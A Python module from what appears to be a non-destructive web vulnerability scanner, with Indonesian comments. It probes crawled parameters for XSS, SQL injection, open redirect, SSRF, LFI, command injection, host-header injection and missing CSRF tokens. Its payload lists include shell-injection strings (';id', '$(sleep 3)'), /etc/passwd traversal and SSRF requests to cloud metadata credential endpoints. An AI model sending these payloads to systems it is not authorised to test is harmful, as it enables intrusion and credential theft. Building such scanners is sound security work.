"""Active vulnerability probes (non-destruktif).

Semua payload bersifat read-only: tidak menulis data, tidak menghapus, tidak
mengubah state server. Setiap check memakai baseline + confidence scoring untuk
menekan false positive. Request selalu lewat ``HttpClient`` sehingga scope guard,
rate limiter, dan budget request tetap berlaku.
"""
from __future__ import annotations

import base64
import hashlib
import re
import time
from typing import Any, Callable
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from ...core.findings import Finding
from ...core.http import HttpClient, RequestBudgetExceeded

# ---------------------------------------------------------------------------
# Payload & signature
# ---------------------------------------------------------------------------
XSS_PAYLOADS = [
    '"><svg/onload=goodseyeXss()>',
    "'><img src=x onerror=goodseyeXss()>",
]
SQLI_ERROR_PAYLOADS = ["'", '"', "'\""]
SQLI_ERROR_SIGNATURES = [
    (re.compile(r"(?i)You have an error in your SQL syntax"), "MySQL"),
    (re.compile(r"(?i)mysqli_sql_exception|Warning:\s*mysqli|mysql_fetch_(?:assoc|array|row)"), "MySQL"),
    (re.compile(r"(?i)SQLSTATE\[[0-9A-Z]+\]"), "SQL"),
    (re.compile(r"(?i)PDOException|PDO::query"), "PHP PDO"),
    (re.compile(r"(?i)pg_query\(\)|PostgreSQL.*ERROR|syntax error at or near"), "PostgreSQL"),
    (re.compile(r"(?i)unterminated quoted string at or near"), "PostgreSQL"),
    (re.compile(r"(?i)Microsoft OLE DB Provider for SQL Server|Unclosed quotation mark after the character string|Incorrect syntax near"), "MSSQL"),
    (re.compile(r"(?i)ORA-\d{5}"), "Oracle"),
    (re.compile(r"(?i)SQLite/JDBCDriver|sqlite3\.OperationalError|unrecognized token:\s*'"), "SQLite"),
    (re.compile(r"(?i)quoted string not properly terminated"), "Oracle"),
    (re.compile(r"(?i)near \"[^\"]{1,30}\": syntax error"), "SQLite"),
]
SQLI_BOOL_TRUE = "' AND '1'='1"
SQLI_BOOL_FALSE = "' AND '1'='2"
SQLI_TIME_PAYLOADS = [
    ("' AND SLEEP(3)-- -", "MySQL"),
    ("'; SELECT pg_sleep(3)-- -", "PostgreSQL"),
    ("'; WAITFOR DELAY '0:0:3'-- -", "MSSQL"),
]
OPEN_REDIRECT_PAYLOADS = ["https://goodseye-redirect.example/", "//goodseye-redirect.example/"]
OPEN_REDIRECT_HOST = "goodseye-redirect.example"
SSRF_PAYLOADS = [
    ("http://169.254.169.254/latest/meta-data/", "aws_metadata"),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "aws_credentials"),
    ("http://metadata.google.internal/computeMetadata/v1/", "gcp_metadata"),
    ("file:///etc/passwd", "file_passwd"),
    ("file:///c:/windows/win.ini", "file_winini"),
]
SSRF_MARKERS = [
    (re.compile(r"(?m)^\s*(?:ami-id|instance-id|placement/|hostname\s*$|iam/)"), "AWS metadata"),
    (re.compile(r"root:[x*!]?:0:0:"), "passwd file"),
    (re.compile(r"(?i)\[fonts\]|\[extensions\]|for 16-bit app support"), "win.ini"),
    (re.compile(r"(?i)computeMetadata|metadata\.google\.internal|project-id|service-accounts"), "GCP metadata"),
]
LFI_PAYLOADS = [
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "../../../../../../windows/win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
]
LFI_MARKERS = [
    (re.compile(r"root:[x*!]?:0:0:"), "/etc/passwd"),
    (re.compile(r"(?i)\[fonts\]|\[extensions\]|for 16-bit app support"), "win.ini"),
    (re.compile(r"<\?php|\$_(?:GET|POST|SERVER)\["), "PHP source (base64)"),
]
CMDI_OUTPUT_PAYLOADS = [";id", "|id", "$(id)", "`id`"]
CMDI_TIME_PAYLOADS = [";sleep 3", "|sleep 3", "$(sleep 3)"]
CMDI_MARKER = re.compile(r"uid=\d+\([A-Za-z0-9_.-]+\)\s+gid=\d+")
HOST_PROBE = "goodseye-host-probe.example"
CSRF_TOKEN_RE = re.compile(r"(?i)(csrf|xsrf|token|authenticity|nonce|verification)")
B64_TOKEN_RE = re.compile(r"[A-Za-z0-9+/]{40,}={0,2}")
TIME_THRESHOLD = 2.5


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------
def _set_param(url: str, param: str, value: str) -> str:
    p = urlparse(url)
    pairs = parse_qsl(p.query, keep_blank_values=True)
    replaced = False
    out: list[tuple[str, str]] = []
    for k, v in pairs:
        if k == param and not replaced:
            out.append((k, value))
            replaced = True
        elif k == param:
            # duplikat: buang agar payload tidak ambigu
            continue
        else:
            out.append((k, v))
    if not replaced:
        out.append((param, value))
    return urlunparse((p.scheme, p.netloc, p.path, p.params, urlencode(out), ""))


def _hash(status: int, body: bytes) -> dict[str, Any]:
    return {
        "status": status,
        "length": len(body),
        "hash": hashlib.sha256(body[:200_000]).hexdigest()[:16],
    }


def _text_of(resp, limit: int = 200_000) -> str:
    ctype = (resp.headers.get("content-type") or "").lower()
    if ctype and not any(t in ctype for t in ("html", "json", "xml", "text", "javascript", "x-www-form-urlencoded")):
        return ""
    try:
        return resp.text[:limit]
    except Exception:
        return ""


def _is_html(resp) -> bool:
    ctype = (resp.headers.get("content-type") or "").lower()
    if "html" in ctype:
        return True
    if not ctype:
        try:
            return resp.text[:200].lstrip().lower().startswith(("<!doctype", "<html"))
        except Exception:
            return False
    return False


def _snippet(text: str, needle: str = "", radius: int = 120) -> str:
    text = (text or "").replace("\r", " ").replace("\n", " ").strip()
    if not text:
        return ""
    if needle:
        idx = text.find(needle)
        if idx >= 0:
            start = max(0, idx - radius)
            return text[start: idx + len(needle) + radius]
    return text[: radius * 2]


def _similar(a: dict[str, Any], b: dict[str, Any]) -> bool:
    if a["status"] != b["status"]:
        return False
    if a["hash"] == b["hash"]:
        return True
    longest = max(a["length"], b["length"], 1)
    return abs(a["length"] - b["length"]) <= max(24, int(longest * 0.03))


def _point_url(point: dict[str, Any]) -> str:
    return point.get("url") or ""


def _point_label(point: dict[str, Any]) -> str:
    method = point.get("method") or "GET"
    return f"{method} {point.get('url')} [{point.get('param')}]"


async def _send(client: HttpClient, point: dict[str, Any], value: str):
    """Kirim satu request ke injection point dengan nilai parameter pengganti."""
    param = point["param"]
    method = (point.get("method") or "GET").upper()
    if method == "GET":
        url = _set_param(point["url"], param, value)
        return await client.get(url, follow_redirects=False, retry_on_block=False)
    data = dict(point.get("form") or {})
    data[param] = value
    return await client.post(point["url"], data=data, follow_redirects=False, retry_on_block=False)


async def _baseline(client: HttpClient, point: dict[str, Any]):
    method = (point.get("method") or "GET").upper()
    try:
        if method == "GET":
            resp = await client.get(point["url"], follow_redirects=False, retry_on_block=False)
        else:
            data = dict(point.get("form") or {})
            resp = await client.post(point["url"], data=data, follow_redirects=False, retry_on_block=False)
    except RequestBudgetExceeded:
        raise
    except Exception:
        return None
    body = resp.content or b""
    return {**_hash(resp.status_code, body), "text": _text_of(resp)}


# ---------------------------------------------------------------------------
# Probes
# ---------------------------------------------------------------------------
async def probe_xss(client: HttpClient, point: dict[str, Any], baseline: dict[str, Any] | None = None) -> dict[str, Any] | None:
    """Reflected XSS: payload HTML mentah ter-refleksi tanpa encoding pada respons HTML."""
    for payload in XSS_PAYLOADS:
        try:
            resp = await _send(client, point, payload)
        except RequestBudgetExceeded:
            raise
        except Exception:
            continue
        if not _is_html(resp):
            continue
        text = _text_of(resp)
        if payload in text:
            idx = text.find(payload)
            evidence = (
                f"Injection point: {_point_label(point)}\n"
                f"Payload: {payload}\n"
                f"HTTP {resp.status_code} · Content-Type: {resp.headers.get('content-type', '-')}\n"
                f"Refleksi mentah (tidak ter-encode) ditemukan tepat seperti payload.\n"
                f"Konteks respons: …{_snippet(text[max(0, idx - 100): idx + len(payload) + 100])}…"
            )
            return {
                "type": "xss", "payload": payload, "evidence": evidence, "confidence": "high",
                "url": resp.request.url if hasattr(resp, "request") and resp.request else point.get("url"),
            }
        # refleksi sebagian: markup di-encode seluruhnya → bukan XSS; tidak ada temuan.
    return None


async def probe_sqli(
    client: HttpClient,
    point: dict[str, Any],
    baseline: dict[str, Any] | None = None,
    *,
    time_based: bool = True,
) -> dict[str, Any] | None:
    """Error-based, boolean-based, dan time-based SQLi heuristic (read-only)."""
    base_text = (baseline or {}).get("text") or ""
    # 1) error-based
    for payload in SQLI_ERROR_PAYLOADS:
        try:
            resp = await _send(client, point, payload)
        except RequestBudgetExceeded:
            raise
        except Exception:
            continue
        text = _text_of(resp)
        if not text:
            continue
        for rx, dbms in SQLI_ERROR_SIGNATURES:
            m = rx.search(text)
            if not m:
                continue
            if rx.search(base_text):
                continue  # sudah ada di baseline → bukan akibat payload
            evidence = (
                f"Injection point: {_point_label(point)}\n"
                f"Payload: {payload}\n"
                f"HTTP {resp.status_code} · indikasi DBMS: {dbms}\n"
                f"Error signature: {m.group(0)[:80]}\n"
                f"Konteks: …{_snippet(text, m.group(0)[:40])}…"
            )
            return {
                "type": "sqli", "subtype": "error-based", "dbms": dbms, "payload": payload,
                "evidence": evidence, "confidence": "high",
            }
    # 2) boolean-based
    try:
        r_true = await _send(client, point, SQLI_BOOL_TRUE)
        r_false = await _send(client, point, SQLI_BOOL_FALSE)
    except RequestBudgetExceeded:
        raise
    except Exception:
        r_true = r_false = None
    if r_true is not None and r_false is not None:
        t_body, f_body = r_true.content or b"", r_false.content or b""
        ft, ff = _hash(r_true.status_code, t_body), _hash(r_false.status_code, f_body)
        differs = ft["status"] != ff["status"] or ft["hash"] != ff["hash"]
        strong = differs and not _similar(ft, ff)
        if strong:
            base = baseline or {}
            true_like_base = _similar(ft, base) if base else False
            false_like_base = _similar(ff, base) if base else False
            # hanya yakinkan bila salah satu sisi mirip baseline atau status sama namun konten berbeda jelas
            if (true_like_base and not false_like_base) or (false_like_base and not true_like_base) or (
                ft["status"] == ff["status"] and abs(ft["length"] - ff["length"]) > max(40, int(max(ft["length"], ff["length"]) * 0.08))
            ):
                evidence = (
                    f"Injection point: {_point_label(point)}\n"
                    f"Payload TRUE: {SQLI_BOOL_TRUE} → HTTP {ft['status']}, len {ft['length']}, hash {ft['hash']}\n"
                    f"Payload FALSE: {SQLI_BOOL_FALSE} → HTTP {ff['status']}, len {ff['length']}, hash {ff['hash']}\n"
                    f"Baseline: HTTP {(baseline or {}).get('status')}, len {(baseline or {}).get('length')}, hash {(baseline or {}).get('hash')}\n"
                    "Respons TRUE dan FALSE berbeda nyata."
                )
                return {
                    "type": "sqli", "subtype": "boolean-based", "payload": f"{SQLI_BOOL_TRUE} / {SQLI_BOOL_FALSE}",
                    "evidence": evidence, "confidence": "medium",
                }
    # 3) time-based
    if time_based:
        base_elapsed = (baseline or {}).get("elapsed", 0.0)
        if base_elapsed and base_elapsed > 1.2:
            return None  # server lambat: timing tidak andal
        for payload, dbms in SQLI_TIME_PAYLOADS:
            started = time.monotonic()
            try:
                resp = await _send(client, point, payload)
            except RequestBudgetExceeded:
                raise
            except Exception:
                continue
            elapsed = time.monotonic() - started
            if elapsed >= TIME_THRESHOLD:
                evidence = (
                    f"Injection point: {_point_label(point)}\n"
                    f"Payload: {payload} ({dbms})\n"
                    f"Waktu respons: {elapsed:.2f}s (baseline {(base_elapsed or 0):.2f}s)\n"
                    f"HTTP {resp.status_code} · panjang {len(resp.content)} B\n"
                    f"Ambang time-based: {TIME_THRESHOLD}s."
                )
                return {
                    "type": "sqli", "subtype": "time-based", "dbms": dbms, "payload": payload,
                    "evidence": evidence, "confidence": "medium", "elapsed": round(elapsed, 2),
                }
    return None


async def probe_open_redirect(client: HttpClient, point: dict[str, Any], baseline: dict[str, Any] | None = None) -> dict[str, Any] | None:
    for payload in OPEN_REDIRECT_PAYLOADS:
        try:
            resp = await _send(client, point, payload)
        except RequestBudgetExceeded:
            raise
        except Exception:
            continue
        location = resp.headers.get("location") or ""
        if OPEN_REDIRECT_HOST in location:
            evidence = (
                f"Injection point: {_point_label(point)}\n"
                f"Payload: {payload}\n"
                f"HTTP {resp.status_code} · Location: {location[:300]}\n"
                "Header Location mengarah ke domain uji eksternal (redirect mengikuti input)."
            )
            return {"type": "open_redirect", "payload": payload, "evidence": evidence, "confidence": "high", "location": location[:300]}
    return None


async def probe_ssrf(client: HttpClient, point: dict[str, Any], baseline: dict[str, Any] | None = None) -> dict[str, Any] | None:
    base_text = (baseline or {}).get("text") or ""
    for payload, label in SSRF_PAYLOADS:
        try:
            resp = await _send(client, point, payload)
        except RequestBudgetExceeded:
            raise
        except Exception:
            continue
        text = _text_of(resp)
        if not text:
            continue
        for rx, marker in SSRF_MARKERS:
            m = rx.search(text)
            if not m:
                continue
            if rx.search(base_text):
                continue
            evidence = (
                f"Injection point: {_point_label(point)}\n"
                f"Payload: {payload} ({label})\n"
                f"HTTP {resp.status_code} · penanda: {marker}\n"
                f"Kutipan: …{_snippet(text, m.group(0)[:40])}…"
            )
            return {"type": "ssrf", "payload": payload, "evidence": evidence, "confidence": "high", "marker": marker}
    return None


def _decode_base64_hits(text: str, limit: int = 40) -> list[str]:
    hits: list[str] = []
    for m in B64_TOKEN_RE.finditer(text or ""):
        token = m.group(0)
        if len(token) % 4:
            token += "=" * (-len(token) % 4)
        try:
            decoded = base64.b64decode(token, validate=False)
        except Exception:
            continue
        if b"<?php" in decoded or b"root:x:0:0:" in decoded or b"root:*:0:0:" in decoded:
            try:
                hits.append(decoded.decode("utf-8", errors="replace")[:2000])
            except Exception:
                hits.append(str(decoded[:2000]))
        if len(hits) >= limit:
            break
    return hits


async def probe_lfi(client: HttpClient, point: dict[str, Any], baseline: dict[str, Any] | None = None) -> dict[str, Any] | None:
    base_text = (baseline or {}).get("text") or ""
    for payload in LFI_PAYLOADS:
        try:
            resp = await _send(client, point, payload)
        except RequestBudgetExceeded:
            raise
        except Exception:
            continue
        text = _text_of(resp)
        if not text:
            continue
        for rx, marker in LFI_MARKERS:
            m = rx.search(text)
            if not m:
                continue
            if rx.search(base_text):
                continue
            evidence = (
                f"Injection point: {_point_label(point)}\n"
                f"Payload: {payload}\n"
                f"HTTP {resp.status_code} · penanda: {marker}\n"
                f"Kutipan: …{_snippet(text, m.group(0)[:40])}…"
            )
            return {"type": "lfi", "payload": payload, "evidence": evidence, "confidence": "high", "marker": marker}
        # base64 wrapper: decode token base64 panjang
        if "php://filter" in payload:
            for decoded in _decode_base64_hits(text)[:3]:
                if "<?" in decoded or "root:" in decoded:
                    evidence = (
                        f"Injection point: {_point_label(point)}\n"
                        f"Payload: {payload}\n"
                        f"HTTP {resp.status_code} · respons base64 berhasil didekode dan memuat source/PHP.\n"
                        f"Hasil dekode (potongan): …{_snippet(decoded, '', 100)}…"
                    )
                    return {"type": "lfi", "payload": payload, "evidence": evidence, "confidence": "high", "marker": "php://filter base64"}
    return None


async def probe_cmdi(
    client: HttpClient,
    point: dict[str, Any],
    baseline: dict[str, Any] | None = None,
    *,
    time_based: bool = True,
) -> dict[str, Any] | None:
    base_text = (baseline or {}).get("text") or ""
    # 1) output-based (read-only `id`)
    for payload in CMDI_OUTPUT_PAYLOADS:
        try:
            resp = await _send(client, point, payload)
        except RequestBudgetExceeded:
            raise
        except Exception:
            continue
        text = _text_of(resp)
        m = CMDI_MARKER.search(text)
        if m and not CMDI_MARKER.search(base_text):
            evidence = (
                f"Injection point: {_point_label(point)}\n"
                f"Payload: {payload}\n"
                f"HTTP {resp.status_code} · output perintah terlihat: {m.group(0)[:80]}\n"
                f"Kutipan: …{_snippet(text, m.group(0))}…"
            )
            return {"type": "cmdi", "subtype": "output", "payload": payload, "evidence": evidence, "confidence": "high"}
    # 2) time-based
    if time_based:
        base_elapsed = (baseline or {}).get("elapsed", 0.0)
        if base_elapsed and base_elapsed > 1.2:
            return None
        for payload in CMDI_TIME_PAYLOADS:
            started = time.monotonic()
            try:
                resp = await _send(client, point, payload)
            except RequestBudgetExceeded:
                raise
            except Exception:
                continue
            elapsed = time.monotonic() - started
            if elapsed >= TIME_THRESHOLD:
                evidence = (
                    f"Injection point: {_point_label(point)}\n"
                    f"Payload: {payload}\n"
                    f"Waktu respons: {elapsed:.2f}s (baseline {(base_elapsed or 0):.2f}s)\n"
                    f"HTTP {resp.status_code} · panjang {len(resp.content)} B\n"
                    f"Ambang time-based: {TIME_THRESHOLD}s."
                )
                return {
                    "type": "cmdi", "subtype": "time-based", "payload": payload,
                    "evidence": evidence, "confidence": "medium", "elapsed": round(elapsed, 2),
                }
    return None


async def probe_host_header(client: HttpClient, url: str, baseline_text: str = "") -> dict[str, Any] | None:
    """Host header injection: cek refleksi Host / X-Forwarded-Host pada body atau Location."""
    for header in ("Host", "X-Forwarded-Host"):
        try:
            resp = await client.get(url, headers={header: HOST_PROBE}, follow_redirects=False, retry_on_block=False)
        except RequestBudgetExceeded:
            raise
        except Exception:
            continue
        body = _text_of(resp)
        location = resp.headers.get("location") or ""
        if HOST_PROBE in body and HOST_PROBE not in baseline_text:
            idx = body.find(HOST_PROBE)
            ctx = _snippet(body, HOST_PROBE)
            evidence = (
                f"URL: {url}\nHeader diuji: {header}: {HOST_PROBE}\n"
                f"HTTP {resp.status_code} · host uji ter-refleksi di body.\nKonteks: …{ctx}…"
            )
            return {"type": "host_header", "header": header, "evidence": evidence, "confidence": "high", "where": "body"}
        if HOST_PROBE in location:
            evidence = (
                f"URL: {url}\nHeader diuji: {header}: {HOST_PROBE}\n"
                f"HTTP {resp.status_code} · Location: {location[:300]}\nHost uji ter-refleksi pada header Location."
            )
            return {"type": "host_header", "header": header, "evidence": evidence, "confidence": "high", "where": "location"}
    return None


def probe_csrf(forms: list[dict[str, Any]], target: str) -> list[Finding]:
    """Periksa form POST tanpa hidden input token-like (indikasi CSRF)."""
    findings: list[Finding] = []
    seen_actions: set[str] = set()
    for form in forms or []:
        if str(form.get("method") or "GET").upper() != "POST":
            continue
        action = str(form.get("action") or "")
        if not action or action in seen_actions:
            continue
        seen_actions.add(action)
        inputs = form.get("inputs") or []
        has_token = any(
            str(i.get("type") or "").lower() == "hidden" and CSRF_TOKEN_RE.search(str(i.get("name") or ""))
            for i in inputs
            if isinstance(i, dict)
        )
        if has_token:
            continue
        names = [str(i.get("name")) for i in inputs if isinstance(i, dict) and i.get("name")]
        findings.append(Finding(
            target=target, module="vuln/active/csrf",
            name=f"Form POST tanpa token anti-CSRF: {action}",
            severity="medium", confidence="medium",
            evidence=(
                f"Halaman: {form.get('page') or '-'}\nAction: {action}\nMethod: POST\n"
                f"Field: {', '.join(names[:25]) or '-'}\n"
                "Tidak ada hidden input dengan nama token-like (csrf/xsrf/token/authenticity/verification)."
            ),
            remediation=(
                "Tambahkan token anti-CSRF per sesi (hidden input / header) yang diverifikasi server, "
                "set cookie SameSite=Lax/Strict, dan validasi Origin/Referer untuk request state-changing."
            ),
            cwe="CWE-352", cvss=6.5, meta={"action": action, "page": form.get("page"), "fields": names[:25]},
        ))
        if len(findings) >= 8:
            break
    return findings


# ---------------------------------------------------------------------------
# Injection point collection
# ---------------------------------------------------------------------------
def _collect_points(
    base_url: str,
    crawl_data: dict[str, Any] | None,
    params: Any,
    max_points: int,
    max_params: int,
) -> list[dict[str, Any]]:
    points: list[dict[str, Any]] = []
    seen: set[tuple[str, str, str]] = set()

    def add(url: str, param: str, method: str = "GET", form: dict[str, str] | None = None) -> None:
        if not url or not param:
            return
        key = (method.upper(), url.split("#")[0], param)
        if key in seen:
            return
        seen.add(key)
        points.append({"url": url.split("#")[0], "param": param, "method": method.upper(), "form": form})

    crawl = crawl_data or {}
    # 1) query parameter pada URL hasil crawl
    for url in crawl.get("urls") or []:
        if not isinstance(url, str) or "?" not in url:
            continue
        q = urlparse(url).query
        keys: list[str] = []
        for k, _ in parse_qsl(q, keep_blank_values=True):
            if k not in keys:
                keys.append(k)
        for k in keys[:max_params]:
            add(url, k, "GET")
        if len(points) >= max_points:
            return points
    # 2) form
    for form in crawl.get("forms") or []:
        if not isinstance(form, dict):
            continue
        action = form.get("action") or base_url
        method = str(form.get("method") or "GET").upper()
        inputs = [i for i in form.get("inputs") or [] if isinstance(i, dict) and i.get("name")]
        skip_types = {"submit", "button", "reset", "image", "file"}
        names = [str(i["name"]) for i in inputs if str(i.get("type") or "text").lower() not in skip_types]
        defaults = {str(i["name"]): str(i.get("value") or "") for i in inputs}
        if method == "GET":
            for n in names[:max_params]:
                add(action, n, "GET")
        else:
            for n in names[:max_params]:
                add(action, n, "POST", form=defaults)
        if len(points) >= max_points:
            return points
    # 3) parameter eksplisit: [{url,param,method,form}] | [(url,param)] | ["param"]
    for item in params or []:
        if isinstance(item, str):
            add(base_url, item, "GET")
        elif isinstance(item, (tuple, list)) and len(item) >= 2:
            add(str(item[0]), str(item[1]), str(item[2]) if len(item) > 2 else "GET")
        elif isinstance(item, dict) and item.get("param"):
            add(str(item.get("url") or base_url), str(item["param"]), str(item.get("method") or "GET"), form=item.get("form"))
        if len(points) >= max_points:
            return points
    return points[:max_points]


# ---------------------------------------------------------------------------
# Orchestrator
# ---------------------------------------------------------------------------
async def run_active(
    client: HttpClient,
    base_url: str,
    *,
    crawl_data: dict[str, Any] | None = None,
    params: Any = None,
    urls: list[str] | None = None,
    oob: Any = None,
    time_based: bool = True,
    max_params: int = 12,
    max_points: int = 12,
    log: Callable[[str], None] | None = None,
) -> dict[str, Any]:
    """Jalankan active probes non-destruktif pada injection point yang terkumpul.

    Return ``{findings, assets, details}``; ``details`` memuat daftar injection
    point, hasil per probe, dan flag ``budget_hit``.
    """
    crawl = dict(crawl_data or {})
    if urls:
        existing = list(crawl.get("urls") or [])
        for u in urls:
            if u not in existing:
                existing.append(u)
        crawl["urls"] = existing
    points = _collect_points(base_url, crawl, params, max_points=max(1, int(max_points)), max_params=max(1, int(max_params)))
    findings: list[Finding] = []
    assets: list[dict[str, Any]] = []
    details: dict[str, Any] = {
        "base_url": base_url, "points": [{k: v for k, v in p.items() if k != "form"} for p in points],
        "results": [], "budget_hit": False, "csrf_forms": 0,
    }
    budget_hit = False

    def hit(kind: str, res: dict[str, Any], point: dict[str, Any]) -> None:
        module = f"vuln/active/{kind}"
        subtype = res.get("subtype") or ""
        names = {
            "xss": "Reflected XSS terdeteksi",
            "sqli": f"Potensi SQL injection ({subtype or 'error-based'})",
            "open_redirect": "Open redirect terdeteksi",
            "ssrf": "Potensi SSRF (server-side request forgery)",
            "lfi": "Potensi LFI / path traversal",
            "cmdi": "Potensi command injection",
            "host_header": "Host header injection",
        }
        med_conf = res.get("confidence") == "medium"
        sev_cvss = {
            "xss": ("medium", 6.1),
            "sqli": ("high", 6.5 if med_conf else 8.1),
            "open_redirect": ("medium", 5.4),
            "ssrf": ("high", 7.5),
            "lfi": ("high", 7.5),
            "cmdi": ("high", 8.0) if med_conf else ("critical", 9.1),
            "host_header": ("medium", 5.4),
        }
        sev, cvss = sev_cvss[kind]
        remediation = {
            "xss": "Encode output sesuai konteks (HTML/JS/URL), terapkan Content-Security-Policy ketat, dan validasi input.",
            "sqli": "Gunakan parameterized query/prepared statement, hindari konkatenasi SQL, dan batasi hak akses user DB.",
            "open_redirect": "Validasi parameter tujuan terhadap allowlist path/domain internal sebelum melakukan redirect.",
            "ssrf": "Batasi skema & tujuan (allowlist), blokir alamat internal/link-local/metadata, dan matikan redirect otomatis di fetcher.",
            "lfi": "Hindari path dari input user; gunakan allowlist nama file/mapping ID dan tolak karakter traversal.",
            "cmdi": "Jangan meneruskan input user ke shell; gunakan API tanpa shell (argv list) dan validasi ketat.",
            "host_header": "Gunakan allowlist Host yang sah, jangan membangun URL absolut dari header Host tanpa validasi.",
        }[kind]
        cwes = {"xss": "CWE-79", "sqli": "CWE-89", "open_redirect": "CWE-601", "ssrf": "CWE-918",
                "lfi": "CWE-22", "cmdi": "CWE-78", "host_header": "CWE-644"}
        finding = Finding(
            target=base_url, module=module, name=f"{names[kind]} pada parameter '{point['param']}'",
            severity=sev[0], confidence=res.get("confidence") or "medium", evidence=res.get("evidence") or "",
            remediation=remediation, cwe=cwes[kind], cvss=cvss,
            meta={"url": point.get("url"), "param": point.get("param"), "method": point.get("method"),
                  "payload": res.get("payload") or "", "subtype": subtype},
        )
        findings.append(finding)
        if log:
            log(f"  [{sev[0].upper()}] {finding.name} @ {point.get('url')} (confidence {finding.confidence})")

    for point in points:
        if budget_hit:
            break
        try:
            base = await _baseline(client, point)
            if base is not None:
                # ukur elapsed baseline untuk perbandingan timing
                started = time.monotonic()
                try:
                    await _baseline(client, point)
                except RequestBudgetExceeded:
                    raise
                except Exception:
                    pass
                base["elapsed"] = time.monotonic() - started
        except RequestBudgetExceeded:
            budget_hit = True
            break
        if base is None:
            continue
        for kind, fn, extra in (
            ("xss", probe_xss, {}),
            ("sqli", probe_sqli, {"time_based": time_based}),
            ("open_redirect", probe_open_redirect, {}),
            ("ssrf", probe_ssrf, {}),
            ("lfi", probe_lfi, {}),
            ("cmdi", probe_cmdi, {"time_based": time_based}),
        ):
            if budget_hit:
                break
            try:
                res = await fn(client, point, base, **extra)
            except RequestBudgetExceeded:
                budget_hit = True
                break
            except Exception as exc:
                if log:
                    log(f"  probe {kind} gagal di {_point_label(point)}: {str(exc)[:120]}")
                continue
            details["results"].append({"kind": kind, "point": _point_label(point), "hit": bool(res),
                                       **({"subtype": res.get("subtype"), "confidence": res.get("confidence")} if res else {})})
            if res:
                hit(kind, res, point)
        if budget_hit:
            break

    # host header injection pada URL utama
    if not budget_hit:
        try:
            base_resp = await client.get(base_url, follow_redirects=False, retry_on_block=False)
            base_text = _text_of(base_resp)
            hh = await probe_host_header(client, base_url, base_text)
            if hh:
                point = {"url": base_url, "param": "(Host header)", "method": "GET"}
                details["results"].append({"kind": "host_header", "point": base_url, "hit": True, "confidence": hh.get("confidence")})
                hit("host_header", hh, point)
        except RequestBudgetExceeded:
            budget_hit = True
        except Exception:
            pass

    # CSRF form check (offline dari data crawl)
    forms = crawl.get("forms") or []
    details["csrf_forms"] = len(forms)
    csrf_findings = probe_csrf(forms, base_url)
    for f in csrf_findings:
        findings.append(f)
        if log:
            log(f"  [MEDIUM] {f.name}")

    details["budget_hit"] = budget_hit
    # aset endpoint unik untuk diff
    seen_assets: set[str] = set()
    for p in points:
        u = p.get("url") or ""
        if u and u not in seen_assets:
            seen_assets.add(u)
            assets.append({"kind": "endpoint", "value": u, "meta": {"source": "active-probe"}})
    if log:
        log(f"  active selesai: {len(points)} injection point, {len(findings)} temuan"
            + (" (budget request tercapai)" if budget_hit else ""))
    return {"findings": findings, "assets": assets, "details": details}
